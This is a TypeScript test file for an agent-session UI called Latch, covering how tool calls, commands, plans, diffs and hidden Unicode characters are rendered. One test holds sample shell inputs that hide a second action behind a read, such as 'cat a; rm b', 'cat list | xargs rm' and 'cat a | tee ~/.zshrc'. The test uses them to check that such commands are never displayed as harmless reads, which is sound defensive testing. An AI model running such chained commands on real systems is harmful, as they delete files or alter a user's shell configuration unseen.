describe("the person's message", () => {
  it('keeps what an undo told the engine apart from what the person wrote', () => {
    const html = renderToStaticMarkup(
      createElement(MessageRow, {
        message: { id: 'u', role: 'user', text: '[Latch] 在这条消息之前，用户撤销了上一轮\n\n接着改', createdAt: new Date().toISOString() },
      }),
    )
    expect(html).toContain('已告诉 Harness 改动被撤销了')
    expect(html).toContain('接着改')
    expect(html.slice(html.indexOf('user-bubble'))).not.toContain('[Latch]')
  })

  it('follows delivery under the bubble, in place of its time, and offers editing only with a place to fork to', () => {
    const message = { id: 'u', role: 'user' as const, text: '问', createdAt: new Date().toISOString() }
    const going = renderToStaticMarkup(createElement(MessageRow, { message, delivery: 'Harness 已开始' }))
    expect(going).toContain('Harness 已开始')
    expect(going).not.toContain('message-meta')
    expect(renderToStaticMarkup(createElement(MessageRow, { message }))).not.toContain('从这里编辑')
    expect(renderToStaticMarkup(createElement(MessageRow, { message, onEdit: noop }))).toContain('从这里编辑')
  })
})

/** Markup without its tags: a command's words, whatever spans colour them. */
const words = (html: string) => html.replace(/<[^>]+>/gu, '')

describe('tool rows and command blocks', () => {
  const run = (extra: Partial<Message>) =>
    renderToStaticMarkup(
      createElement(ToolCard, {
        message: tool({ toolName: 'bash', state: 'running', tool: { kind: 'execute', input: '{"command":"pnpm test"}' }, ...extra }),
      }),
    )
  const tail = (html: string) => /<pre class="command-tail"[^>]*>(.*?)<\/pre>/su.exec(html)?.[1]

  it('keeps a command that only just started a row, and draws the well once it has run a second', () => {
    const ago = (ms: number) => new Date(Date.now() - ms).toISOString()
    expect(run({ startedAt: ago(100) })).toContain('tool-card tool-running is-command"')
    expect(run({ startedAt: ago(5_000) })).toContain('tool-card tool-running is-command is-block')
  })

  it('draws the run glyph and accents only the program in its command heading', () => {
    const html = run({})
    expect(html).toContain('tool-card tool-running is-command is-block')
    expect(html).toContain('class="kind-glyph" data-tint="run"')
    expect(html).toContain('<span class="command-program">pnpm</span> test')
    expect(words(html).match(/pnpm test/gu)).toHaveLength(1)
    // The verb stays for assistive technology; the glyph says it to the eye.
    expect(html).toContain('class="process-verb sr-only">运行</span>')
    expect(html).not.toContain('退出码')
  })

  it('shows the last lines of the output the tool reported while folded, with the block caret only while it runs', () => {
    const output = Array.from({ length: 9 }, (_, index) => `line ${index + 1}`).join('\n') + '\n\n'
    const running = run({ tool: { kind: 'execute', input: '{"command":"pnpm test"}', output } })
    expect(tail(running)).toContain('line 5\nline 6\nline 7\nline 8\nline 9')
    expect(tail(running)).not.toContain('line 4')
    expect(running).toContain('command-caret')
    // The tail repeats what the opened block holds whole, so it never auto-opens and is not read twice.
    expect(running).toContain('aria-expanded="false"')
    expect(running).not.toContain('tool-output')
    expect(commandTail('a\nb\nc', 2)).toBe('b\nc')
    // One screen line each: a line that could not show whole is cut for the tail and whole in the opened output.
    const long = commandTail(`${'x'.repeat(2000)}\nend`)
    expect(long.split('\n').map(line => line.length)).toEqual([400, 3])
  })

  it('makes a settled command one row: no block and no output until it is opened', () => {
    const output = Array.from({ length: 9 }, (_, index) => `line ${index + 1}`).join('\n')
    const done = run({ state: 'completed', tool: { kind: 'execute', input: '{"command":"pnpm test"}', output } })
    expect(done).toContain('tool-card tool-completed is-command"')
    expect(done).not.toContain('is-block')
    expect(done).not.toContain('command-tail')
    expect(done).not.toContain('command-caret')
    expect(done).not.toContain('line 9')
    expect(done).toContain('class="kind-glyph" data-tint="run"')
    for (const state of ['cancelled', 'queued', 'awaiting-approval'] as const)
      expect(run({ state, tool: { kind: 'execute', input: '{"command":"pnpm test"}', output } })).not.toContain('is-block')
  })

  it('shows the command a shell wrapper carried, and keeps the reported line in the tooltip', () => {
    const reported = `/bin/zsh -lc 'rg --files -g '"'"'AGENTS.md'"'"' /Users/me/work/app'`
    const message = tool({
      toolName: 'shell',
      state: 'completed',
      tool: { kind: 'execute', title: reported, input: JSON.stringify({ command: reported, cwd: '/Users/me/work/app' }) },
    })
    const html = renderToStaticMarkup(
      createElement(FileSession.Provider, { value: { id: 's', folder: '/Users/me/work/app' } }, createElement(ToolCard, { message })),
    )
    // Paths in a command are written as reported: nothing is rewritten.
    const object = /<span class="process-object is-mono">(.*?)<\/span><\/span>/u.exec(html)?.[1]
    expect(words(object ?? '')).toBe('rg --files -g &#x27;AGENTS.md&#x27; /Users/me/work/app')
    expect(html).toContain(`title="${reported.replaceAll('"', '&quot;').replaceAll("'", '&#x27;')}"`)
    // A shape Latch does not recognise, or a shell that is not the system's, is shown as reported.
    const odd = run({ tool: { kind: 'execute', input: JSON.stringify({ command: 'bash -lc "echo $HOME"' }) } })
    expect(words(odd)).toContain('bash -lc &quot;echo $HOME&quot;')
    const own = run({ tool: { kind: 'execute', input: JSON.stringify({ command: "/Users/me/proj/tools/bash -c 'pnpm test'" }) } })
    expect(words(own)).toContain('/Users/me/proj/tools/bash -c &#x27;pnpm test&#x27;')
  })

  it('draws no tail for a command without reported output, not even its plain-text form', () => {
    const html = run({ state: 'completed', text: 'pnpm test', tool: { kind: 'execute', input: '{"command":"pnpm test"}' } })
    expect(html).toContain('is-command')
    expect(html).not.toContain('command-tail')
  })

  it('marks a failed command on its collapsed row and leaves the reason, output and retry in the details', () => {
    for (const output of [undefined, 'error: clears the key\nTests 1 failed']) {
      const html = renderToStaticMarkup(
        createElement(ToolCard, {
          message: tool({
            toolName: 'bash',
            state: 'failed',
            text: '2 个测试未通过',
            tool: { kind: 'execute', input: '{"command":"pnpm test"}', ...(output ? { output } : {}) },
          }),
          onRetry: noop,
        }),
      )
      expect(words(html)).toContain('pnpm test')
      expect(html).toContain('aria-expanded="false"')
      expect(html).toContain('process-failed')
      expect(html).not.toMatch(/is-block|command-tail|2 个测试未通过|clears the key|Tests 1 failed|重试/u)
    }
  })

  it('draws a command its Harness classified as a read, a listing or a search as that row, and never guesses one', () => {
    const acted = (inner: string, actions: NonNullable<Message['tool']>['actions'], extra: Partial<Message> = {}) => {
      const command = `/bin/zsh -lc '${inner}'`
      return renderToStaticMarkup(
        createElement(
          FileSession.Provider,
          { value: { id: 's', folder: '/work/app' } },
          createElement(ToolCard, {
            message: tool({
              toolName: 'execute',
              state: 'completed',
              tool: {
                kind: 'execute',
                title: command,
                input: JSON.stringify({ command, cwd: '/work/app' }),
                output: 'alpha',
                ...(actions ? { actions } : {}),
              },
              ...extra,
            }),
          }),
        ),
      )
    }
    const read = acted('cat docs/notes.txt', [{ kind: 'read', path: '/work/app/docs/notes.txt' }])
    expect(read).toContain('data-kind="read"')
    expect(read).toContain('<span class="process-verb">读取</span>')
    expect(read).toContain('<span class="process-folder">docs/</span>')
    expect(read).toContain('<span class="process-name">notes.txt</span>')
    expect(read).not.toContain('is-command')
    expect(read).not.toContain('command-tail')
    // The reported command stays one step away.
    expect(read).toContain('title="/bin/zsh -lc &#x27;cat docs/notes.txt&#x27;"')
    const listed = acted('ls -la docs', [{ kind: 'list', path: 'docs/' }])
    expect(listed).toContain('<span class="process-verb">列出</span>')
    expect(listed).toContain('<span class="process-name">docs</span>')
    expect(acted('ls', [{ kind: 'list' }])).toContain('当前文件夹')
    const searched = acted('rg -n alpha notes.txt', [{ kind: 'search', query: 'alpha', path: 'notes.txt' }])
    expect(searched).toContain('data-kind="search"')
    expect(searched).toContain('<span class="process-verb">搜索</span>')
    expect(searched).toContain('<span class="process-object is-mono">alpha</span>')
    const several = acted('multi', [
      { kind: 'read', path: 'a' },
      { kind: 'read', path: 'b' },
      { kind: 'search', query: 'x' },
    ])
    expect(several).toContain('读取 2 个文件，搜索 1 次')
    // Running, it is already the quiet row; waiting to be allowed, it is the command.
    expect(acted('cat docs/notes.txt', [{ kind: 'read', path: '/work/app/docs/notes.txt' }], { state: 'running' })).toContain(
      'data-kind="read"',
    )
    const waiting = acted('cat docs/notes.txt', [{ kind: 'read', path: '/work/app/docs/notes.txt' }], { state: 'awaiting-approval' })
    expect(waiting).toContain('is-command')
    expect(words(waiting)).toContain('cat docs/notes.txt')
    // Without the Harness's word for it, a command that plainly reads a file is still a command.
    const unclassified = acted('cat docs/notes.txt', undefined)
    expect(unclassified).toContain('data-kind="execute"')
    expect(unclassified).toContain('is-command')
    // A classification may only make a plain command quieter: one that pipes, chains, redirects or substitutes can do
    // more than it names, so it stays a command, whatever the Harness called it.
    const piped = acted('cat a | wc -l', [{ kind: 'read', path: '/work/app/a' }])
    expect(piped).toContain('data-kind="execute"')
    expect(piped).toContain('is-command')
    expect(words(piped)).toContain('cat a | wc -l')
    expect(piped).not.toContain('读取')
    for (const inner of [
      'cat list | xargs rm',
      'cat a; rm b',
      'cat a && rm b',
      'cat a & rm b',
      'cat a > b',
      'cat < a',
      'cat `which x`',
      'cat $(which x)',
      'cat a | tee ~/.zshrc',
    ]) {
      const row = acted(inner, [{ kind: 'read', path: '/work/app/a' }])
      expect([inner, row.includes('data-kind="execute"'), row.includes('is-command'), row.includes('读取')]).toEqual([
        inner,
        true,
        true,
        false,
      ])
    }
    // So is one whose line Latch cannot read on one line.
    const lines = renderToStaticMarkup(
      createElement(ToolCard, {
        message: tool({
          toolName: 'execute',
          state: 'completed',
          tool: {
            kind: 'execute',
            title: 'cat a',
            input: JSON.stringify({ command: 'cat a\nrm b' }),
            actions: [{ kind: 'read', path: 'a' }],
          },
        }),
      }),
    )
    expect(lines).toContain('data-kind="execute"')
    // Another tool's row never takes a command's classification.
    const other = renderToStaticMarkup(
      createElement(ToolCard, {
        message: tool({
          toolName: 'fetch',
          state: 'completed',
          tool: { kind: 'fetch', input: '{"url":"https://example.com"}', actions: [{ kind: 'read', path: 'x' }] },
        }),
      }),
    )
    expect(other).toContain('data-kind="fetch"')
  })

  it("keeps a command a plain row where its command line is unknown, and among a subagent's steps", () => {
    const html = run({ tool: { kind: 'execute', title: 'Run tests' } })
    expect(html).not.toContain('is-command')
    expect(html).not.toContain('sh-command')
    // A row without a verb must not render an empty verb span inside the flex label (which would add an 8px gap).
    expect(html).not.toContain('process-verb')
    const other = renderToStaticMarkup(
      createElement(ToolCard, {
        message: tool({ toolName: 'manage_task', state: 'completed', tool: { kind: 'other', title: 'Run manage_task' } }),
      }),
    )
    expect(other).not.toContain('process-verb')
    expect(other).toContain('<span class="process-object">Run manage_task</span>')
    const step = renderToStaticMarkup(
      createElement(ToolCard, {
        message: tool({ toolName: 'bash', state: 'running', tool: { kind: 'execute', input: '{"command":"pnpm test"}', output: 'ok' } }),
        inline: true,
      }),
    )
    expect(step).not.toContain('is-command')
    expect(step).not.toContain('command-tail')
    expect(step).toContain('<span class="process-verb">运行</span>')
  })

  it('writes a path in mono from the session folder, the folder apart from the name so the name never gives way', () => {
    const long = '/work/latch/apps/web/src/components/deeply/nested/folder/with/a/very/long/name/ToolCard.tsx'
    const html = renderToStaticMarkup(
      createElement(
        FileSession.Provider,
        { value: { id: 's', folder: '/work/latch' } },
        createElement(ToolCard, {
          message: tool({ toolName: 'read_file', state: 'completed', tool: { kind: 'read', locations: [long] } }),
        }),
      ),
    )
    expect(html).toContain('class="process-object is-path"')
    expect(html).toContain('<span class="process-folder">apps/web/src/components/deeply/nested/folder/with/a/very/long/name/</span>')
    expect(html).toContain('<span class="process-name">ToolCard.tsx</span>')
    expect(html).not.toContain('/work/latch/')
    // A settled call draws no kind icon: the verb says what it was.
    expect(html).toContain('<span class="ui-status-glyph-current"></span>')
    expect(rowPath({ kind: 'read', input: '{"path":"README.md"}' }, 'README.md', undefined)).toEqual({ folder: '', name: 'README.md' })
    expect(
      rowPath({ kind: 'edit', diffs: [{ path: 'src/a.ts', oldText: '', newText: 'x\n', previous: 'none' }] }, 'a.ts · 1 行', undefined),
    ).toEqual({
      folder: 'src/',
      name: 'a.ts · 1 行',
    })
    expect(rowPath({ kind: 'search', input: '{"query":"x"}' }, 'x', undefined)).toBeUndefined()
  })
})

describe('the turn footer', () => {
  it("leaves the turn's changes to its card: the menu has no entry for them", () => {
    const html = renderToStaticMarkup(
      createElement(
        ChangesLinkContext.Provider,
        { value: { open: noop, turns: true } as ChangesLink },
        createElement(TurnFooter, {
          turn: { key: 'u', user: { id: 'u', role: 'user', text: 'hi', turnId: 't1' }, replies: [] },
          actions: { onCopy: noop },
        }),
      ),
    )
    expect(html).not.toContain('查看这一轮的改动')
  })
})

describe('a file edit and the right panel', () => {
  const diffs = [{ path: 'src/a.ts', oldText: 'x\n', newText: 'y\n', previous: 'text' as const }]
  const row = (link: ChangesLink | null) =>
    renderToStaticMarkup(
      createElement(
        ChangesLinkContext.Provider,
        { value: link },
        createElement(ToolCard, { message: tool({ state: 'completed', tool: { kind: 'edit', diffs } }) }),
      ),
    )

  it.each([null, { open: noop, turns: true }])('offers the inline edit whether or not the changes panel is available', link => {
    const html = row(link)
    expect(html).toContain('aria-expanded="false"')
    expect(html).toContain('process-chevron')
  })

  it('accepts the right-panel tool diff opener context on edit rows', () => {
    const html = renderToStaticMarkup(
      createElement(
        ToolDiffOpenContext.Provider,
        { value: noop },
        createElement(ToolCard, { message: tool({ state: 'completed', tool: { kind: 'edit', diffs } }) }),
      ),
    )
    expect(html).toContain('aria-expanded="false"')
    expect(html).toContain('+1')
  })
})

describe('system notes', () => {
  it('draws a note that reports a failure in red and any other note as neutral information', () => {
    const failed = renderToStaticMarkup(
      createElement(MessageRow, { message: { id: 'n1', role: 'system', text: '模型服务返回错误（HTTP 503）', state: 'failed' } }),
    )
    expect(failed).toMatch(/<article class="message message-system is-failed"[^>]*><span[^>]*><svg[^>]*latch-glyph-close/)
    const note = renderToStaticMarkup(createElement(MessageRow, { message: { id: 'n2', role: 'system', text: '已自动拒绝' } }))
    expect(note).toMatch(/<article class="message message-system"[^>]*><span[^>]*><svg[^>]*latch-glyph-info/)
  })
})

describe('turn footers', () => {
  const turn: Message[] = [
    { id: 'u1', role: 'user', text: '一' },
    { id: 'before', role: 'assistant', text: 'before', usage: { inputTokens: 100, outputTokens: 10 } },
    tool({ state: 'completed' }),
    { id: 'after', role: 'assistant', text: 'after', usage: { inputTokens: 200, outputTokens: 20 } },
    { id: 'u2', role: 'user', text: '二' },
    { id: 'next', role: 'assistant', text: '进行中' },
  ]

  const render = (active: boolean) =>
    renderToStaticMarkup(
      createElement(Transcript, {
        detail: {
          summary: { harnessId: 'standard', id: 's', title: 't', status: active ? 'running' : 'idle', updatedAt: '' },
          messages: turn,
          approvals: [],
          liveText: '',
          cursor: 1,
        },
        approvals: [],
        harnessName: 'Agent',
        active,
      }),
    )

  it('keeps copying available during a turn and adds settled facts only after it finishes', () => {
    const settled = render(false)
    expect(settled.match(/class="turn-footer[ "]/g)).toHaveLength(2)
    expect(textsOf(settled, 'turn-facts').join(' ')).toContain('输入 300 tokens')
    expect(textsOf(settled, 'turn-facts').join(' ')).toContain('输出 30 tokens')
    const running = render(true)
    expect(running.match(/class="turn-footer[ "]/g)).toHaveLength(2)
    expect(textsOf(running, 'turn-facts')).toHaveLength(1)
    // The title row says running once: under the turn it is only announced, never drawn.
    expect(running).not.toContain('status-line')
    expect(running).toContain('<p role="status" aria-live="polite" class="sr-only">运行中</p>')
  })

  it('renders no copy control between tool calls of one turn', () => {
    const detail: TaskDetail = {
      summary: { harnessId: 'standard', id: 's', title: 't', status: 'idle', updatedAt: '' },
      messages: turn.slice(0, 4),
      approvals: [],
      liveText: '',
      cursor: 1,
    }
    const html = renderToStaticMarkup(createElement(Transcript, { detail, approvals: [], harnessName: 'Agent' }))
    expect(html.match(/class="turn-footer[ "]/g)).toHaveLength(1)
    expect(html.match(/aria-label="复制"/g)).toHaveLength(2)
    expect(textsOf(html, 'turn-facts').join(' ')).toContain('输入 300 tokens')
  })
})

describe('plan', () => {
  const plan = [
    { content: 'Read', status: 'completed' as const },
    { content: 'Write', status: 'in_progress' as const },
    { content: 'Verify', status: 'pending' as const },
    { content: 'Legacy', status: 'skipped' as const },
    { content: 'Deploy', status: 'failed' as const },
  ]
  it('marks the step in progress with a still three-dot mark and live subagent activity, reading as unfinished once settled', () => {
    // The running tool turns its spinner on its own row; the plan adds none.
    const running = renderToStaticMarkup(createElement(PlanList, { plan, active: true, activity: '3 个子 Agent 运行中' }))
    expect(running).toContain('lucide-circle-ellipsis')
    expect(running).toContain('lucide-circle-dashed')
    expect(running).toContain('3 个子 Agent 运行中')
    expect(running).toContain('，进行中')
    expect(running).toContain('，已跳过')
    expect(running).toContain('plan-failed-word')
    expect(running).not.toMatch(/ui-spinner/)
    const settled = renderToStaticMarkup(createElement(PlanList, { plan, active: false, activity: '3 个子 Agent 运行中' }))
    expect(settled).toContain('class="plan-list is-settled"')
    expect(settled).not.toContain('lucide-circle-ellipsis')
    expect(settled).not.toMatch(/ui-spinner/)
    expect(settled).toContain('，未完成')
  })

  it('renders a late active step with its activity without mounting thousands of other steps', () => {
    const steps = Array.from({ length: 2001 }, (_, index) => ({
      content: 'Step ' + index,
      status: index === 2000 ? ('in_progress' as const) : ('completed' as const),
    }))
    const running = renderToStaticMarkup(createElement(PlanList, { plan: steps, active: true, activity: '正在验证' }))
    expect(running.match(/class="plan-entry /gu)).toHaveLength(24)
    expect(running).toContain('Step 2000')
    expect(running).toContain('正在验证')
    expect(running).not.toContain('Step 0<')
  })

  it('renders an open inline checklist card below prose with running subagent summary, folds earlier turns, and omits quiet checklist tool rows', () => {
    const runningDetail: TaskDetail = {
      summary: {
        id: 's-plan',
        harnessId: 'agy',
        title: 'Checklist',
        status: 'running',
        updatedAt: '2026-12-01T12:00:05.000Z',
        runId: 'r-2',
      },
      messages: [
        {
          id: 'u-1',
          role: 'user',
          text: '第一轮规划',
          turn: {
            endedAt: '2026-12-01T12:00:01.000Z',
            activeMs: 1200,
            plan: [
              { content: '切出独立分支', status: 'completed' },
              { content: '梳理现有协议', status: 'completed' },
            ],
          },
        },
        { id: 'a-1', role: 'assistant', text: '第一轮已完成。', state: 'completed' },
        {
          id: 'u-2',
          role: 'user',
          text: '并行调研',
          turnId: 'r-2',
          turn: {
            plan: [
              { content: '梳理 Agent 侧附件与产物的数据链路', status: 'in_progress' },
              { content: '梳理评测后端对附件的存储与接口', status: 'pending' },
              { content: '给出可行性结论与分期建议', status: 'pending' },
            ],
          },
        },
        {
          id: 'sub-1',
          role: 'tool',
          toolName: 'subagent',
          text: '',
          state: 'running',
          subagent: { title: '链路调研', status: 'running', steps: [] },
        },
        {
          id: 'sub-2',
          role: 'tool',
          toolName: 'subagent',
          text: '',
          state: 'running',
          subagent: { title: '后端调研', status: 'running', steps: [] },
        },
        {
          id: 'sub-3',
          role: 'tool',
          toolName: 'subagent',
          text: '',
          state: 'running',
          subagent: { title: '前端调研', status: 'running', steps: [] },
        },
        {
          id: 'tool-plan-call',
          role: 'tool',
          toolName: 'update_steps',
          text: '{"steps":[]}',
          state: 'completed',
          tool: { title: 'update_steps', input: '{"steps":[]}' },
        },
        {
          id: 'a-2',
          role: 'assistant',
          text: '三个只读调研已并行启动。',
          state: 'completed',
        },
      ],
      approvals: [],
      liveText: '',
      cursor: 2,
    }
    const html = renderToStaticMarkup(
      createElement(Transcript, { detail: runningDetail, approvals: [], harnessName: 'Agent', active: true }),
    )
    // Earlier settled turn folds its card header (aria-expanded="false"), while the running latest turn opens its card (aria-expanded="true").
    expect(html.match(/class="plan-card"/g)).toHaveLength(2)
    expect(html).toContain('class="plan-card-head" aria-expanded="false"')
    expect(html).toContain('class="plan-card-head" aria-expanded="true"')
    // The running turn shows the prose before the inline plan card, with "3 个子 Agent 运行中" under the active step, and hides the quiet update_steps row.
    expect(html.indexOf('三个只读调研已并行启动。')).toBeLessThan(html.indexOf('梳理 Agent 侧附件与产物的数据链路'))
    expect(html).toContain('3 个子 Agent 运行中')
    expect(html).not.toContain('data-message-id="tool-plan-call"')
  })
})

describe('write diff presentation', () => {
  it('keeps changes readable without exposing digest metadata or a redundant new-file badge', async () => {
    const text = 'export const answer = 42\n'
    const expected = hashDisplay(sha256Hex(text))
    expect(await contentHash(text)).toBe(expected)
    for (const html of [
      renderToStaticMarkup(createElement(DiffView, { diffs: [{ path: 'src/a.ts', newText: text, previous: 'none' }] })),
      renderToStaticMarkup(
        createElement(Drawer, {
          message: tool(),
          onDecide: noop,
          approval: approval({
            risk: 'R2',
            arguments: JSON.stringify({ path: 'src/a.ts', content: text }),
            tool: { diffs: [{ path: 'src/a.ts', newText: text, previous: 'none' }] },
          }),
        }),
      ),
    ]) {
      expect(html).toContain('a.ts')
      expect(html).toContain('export const answer = 42')
      expect(html).not.toContain('新内容哈希')
      expect(html).not.toContain(expected)
      expect(html).not.toContain('>新文件<')
    }
  })
})

describe('names and text in security UI', () => {
  const visible = (text: string) => renderToStaticMarkup(createElement(VisibleText, { text }))

  it('keeps emoji joiners inside an emoji and still marks every other hidden character', () => {
    for (const name of ['❤️ iPhone', '👨‍💻 Mac', '1️⃣ 号机']) {
      expect(hasHiddenCharacters(name)).toBe(false)
      expect(visible(name)).toBe(name)
      expect(escapeHiddenCharacters(name)).toBe(name)
    }
    // A joiner or selector outside an emoji sequence is still shown.
    expect(visible('a\u200Db')).toBe('a<span class="hidden-char" title="不可见或改变显示方向的字符 U+200D">\\u{200D}</span>b')
    expect(escapeHiddenCharacters('x\uFE0F')).toBe('x\\u{FE0F}')
    expect(hasHiddenCharacters('👨\u200D')).toBe(true)
    // Tab, LF and CRLF stay as layout; a lone CR does not.
    expect(visible('a\tb\r\nc\nd')).toBe('a\tb\r\nc\nd')
    expect(escapeHiddenCharacters('a\rb\r\n')).toBe('a\\u{000D}b\r\n')
    // Combining marks beyond four in a row.
    expect(escapeHiddenCharacters('e\u0301\u0301\u0301\u0301\u0301')).toBe('e\u0301\u0301\u0301\u0301\\u{0301}')
    // A literal backslash-u written in the text is not mistaken for a mark.
    expect(visible('\\u{202E}\u202E')).toBe('\\u{202E}<span class="hidden-char" title="不可见或改变显示方向的字符 U+202E">\\u{202E}</span>')
  })

  it('shows device names escaped where a device is revoked', () => {
    expect(deviceLabel('Mac\u202Ekoob')).toBe('Mac\\u{202E}koob')
    expect(deviceLabel('👨‍💻 Mac')).toBe('👨‍💻 Mac')
    expect(deviceLabel('')).toBe('未命名设备')
  })
})

describe('units', () => {
  it('leaves no bare number in a footer, the live line or a row of the session information', () => {
    const usage = { inputTokens: 12_431, outputTokens: 3100 }
    const settled: TaskDetail = {
      summary: session({ status: 'cancelled' }),
      messages: [
        { id: 'u1', role: 'user', text: '一', createdAt: localIso(1), turn: { endedAt: localIso(2), activeMs: 72_000, waitMs: 20_000 } },
        { id: 'a1', role: 'assistant', text: '好', usage, completedAt: localIso(2) },
        { id: 'u2', role: 'user', text: '二', createdAt: localIso(3) },
        { id: 'a2', role: 'assistant', text: '部分', state: 'cancelled' },
      ],
      approvals: [],
      liveText: '',
      cursor: 1,
      usageReport: { contextUsed: 74_210, contextSize: 200_000, cost: { amount: 0.04, currency: 'USD' }, at: localIso(3) },
    }
    const running: TaskDetail = {
      summary: session({ status: 'running' }),
      messages: [
        { id: 'u', role: 'user', text: '一', createdAt: localIso(4) },
        { id: 'a', role: 'assistant', text: '一', usage },
      ],
      approvals: [],
      liveText: '二',
      liveMessageId: 'live',
      cursor: 1,
      runStartedAt: localIso(4),
      lastOutputAt: localIso(4),
    }
    const footers = textsOf(transcriptOf(settled, false), 'turn-facts')
    expect(footers.join(' | ')).toMatch(/输入 12\.4k tokens.*输出 3\.1k tokens.*上下文 74\.2k tokens/u)
    expect(transcriptOf(running, true)).toContain('status-line')
    const crumb = renderToStaticMarkup(
      createElement(SessionFacts, {
        summary: session({ createdAt: localIso(1), usage, cwd: '/work/app' }),
        detail: settled,
        harness: undefined,
        gate: { kind: 'open' },
      }),
    )
    const rows = textsOf(crumb, 'crumb-value')
    expect(rows.join(' | ')).toMatch(/12\.4k tokens.*3\.1k tokens/u)
    for (const text of [...footers, ...rows]) expect({ text, bare: bareNumbers(text) }).toEqual({ text, bare: [] })
    // The check itself finds a count without its unit.
    expect(bareNumbers('输入 12.4k · 输出 3.1k tokens · 用时 72')).toEqual(['12', '4', '72'])
  })
})
